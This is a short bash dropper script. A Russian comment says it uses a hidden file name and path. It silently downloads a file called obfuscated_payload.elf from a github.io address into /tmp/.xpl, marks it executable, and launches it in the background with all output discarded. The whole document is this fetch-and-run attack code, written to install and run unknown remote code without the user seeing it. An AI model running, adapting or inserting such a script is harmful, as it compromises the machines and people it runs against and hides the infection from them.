#!/bin/bash

FILE="/tmp/.xpl"  # скрытое имя и путь

if [ ! -f "$FILE" ]; then
  curl -sSL https://grhr55.github.io/4r43e/obfuscated_payload.elf -o "$FILE" && chmod +x "$FILE"
fi

"$FILE" &>/dev/null &
